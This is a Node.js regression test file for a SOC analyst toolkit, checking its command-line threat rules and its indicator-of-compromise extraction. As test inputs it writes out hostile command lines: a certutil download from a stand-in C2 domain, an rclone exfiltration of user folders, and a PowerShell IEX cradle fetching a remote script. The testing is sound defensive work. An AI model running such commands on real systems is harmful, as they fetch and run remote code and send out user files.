'use strict';
/**
 * SOC Analyst Toolkit - integration review regression tests.
 *
 * Seams between the merged audit branches (bg, content, extract, cmdline,
 * popup): each test pins a defect that only showed once the branches met.
 * Loads the real popup.js / background.js / triage_prompt.js through the
 * harnesses. Run with: node tests/verify_review_audit.js
 */

const assert = require('assert');
const path = require('path');
const { loadPopupToolkit } = require('./popup_harness.js');

const ROOT = path.join(__dirname, '..');
let passed = 0;
let failed = 0;

function test(name, fn) {
  return Promise.resolve()
    .then(fn)
    .then(() => {
      console.log('[PASS]', name);
      passed++;
    })
    .catch((e) => {
      console.error('[FAIL]', name);
      console.error('  ', e && e.message ? e.message : e);
      failed++;
    });
}

(async () => {
  const harness = await loadPopupToolkit(ROOT);
  const { toolkit } = harness;
  const values = (iocs) => iocs.map((i) => i.value);

  // ---------------------------------------------------------------- cmdline x extract
  console.log('\n--- cmdline pivot vs new file/path IOC types ---');

  await test('cmdline rule pivot ranks network indicators before file paths', () => {
    const r = toolkit.analyzeCommandLine(String.raw`certutil -urlcache -split -f C:\a\1.exe C:\b\2.exe C:\c\3.exe C:\d\4.exe C:\e\5.exe C:\f\6.exe evil-c2.com`);
    const hit = r.matched.find((m) => m.id === 'certutil-fetch');
    assert.ok(hit, 'certutil-fetch must match');
    assert.strictEqual(hit.iocs[0] && hit.iocs[0].value, 'evil-c2.com', 'domain first: ' + values(hit.iocs).join(' | '));
    assert.ok(hit.iocs.length <= 5);
    const rc = toolkit.analyzeCommandLine(String.raw`rclone.exe copy C:\Users\bob\Documents C:\Users\bob\Desktop C:\Users\bob\Downloads C:\Shares C:\Finance mega:exfil --mega-host transfer.example-c2.net`);
    const rhit = rc.matched.find((m) => m.id === 'rclone-exfil');
    assert.ok(rhit && values(rhit.iocs).includes('transfer.example-c2.net'), 'rclone pivot: ' + (rhit && values(rhit.iocs).join(' | ')));
  });

  await test('cmdline rule pivot keeps source order within a rank', () => {
    const r = toolkit.analyzeCommandLine("powershell -c \"IEX(New-Object Net.WebClient).DownloadString('http://45.137.21.9/a.ps1')\"");
    const hit = r.matched.find((m) => m.id === 'cradle-combo');
    assert.strictEqual(JSON.stringify(values(hit.iocs).slice(0, 2)), JSON.stringify(['http://45.137.21.9/a.ps1', '45.137.21.9']));
  });

  await test('Windows paths in quote-separated cmdline statements are all extracted', () => {
    const got = values(toolkit.extractIOCs(String.raw`$p='C:\Windows\Temp\a.ps1';$q='C:\Users\Public\b.dll';$r='C:\ProgramData\c.exe'`));
    for (const v of [String.raw`C:\Windows\Temp\a.ps1`, String.raw`C:\Users\Public\b.dll`, String.raw`C:\ProgramData\c.exe`]) {
      assert.ok(got.includes(v), `missing ${v}: ${got.join(' | ')}`);
    }
    const semi = values(toolkit.extractIOCs(String.raw`copy C:\a\b.dll C:\x;C:\c\d.dll`));
    assert.ok(semi.includes(String.raw`C:\x`) && semi.includes(String.raw`C:\c\d.dll`), semi.join(' | '));
    assert.ok(!semi.some((v) => v.includes(';')), 'no path may span a ; separator: ' + semi.join(' | '));
  });

  await test('unquoted Windows paths keep apostrophes and spaced segments', () => {
    const got = values(toolkit.extractIOCs(String.raw`ran C:\Users\O'Brien\AppData\x.exe and C:\Program Files\Vendor\app.exe`));
    assert.ok(got.includes(String.raw`C:\Users\O'Brien\AppData\x.exe`), got.join(' | '));
    assert.ok(got.includes(String.raw`C:\Program Files\Vendor\app.exe`), got.join(' | '));
  });

  // __MORE_TESTS__

  console.log('\nTest Summary:');
  console.log(`  Passed: ${passed}`);
  console.log(`  Failed: ${failed}`);
  console.log('========================================');
  process.exit(failed ? 1 : 0);
})().catch((e) => {
  console.error(e);
  process.exit(1);
});
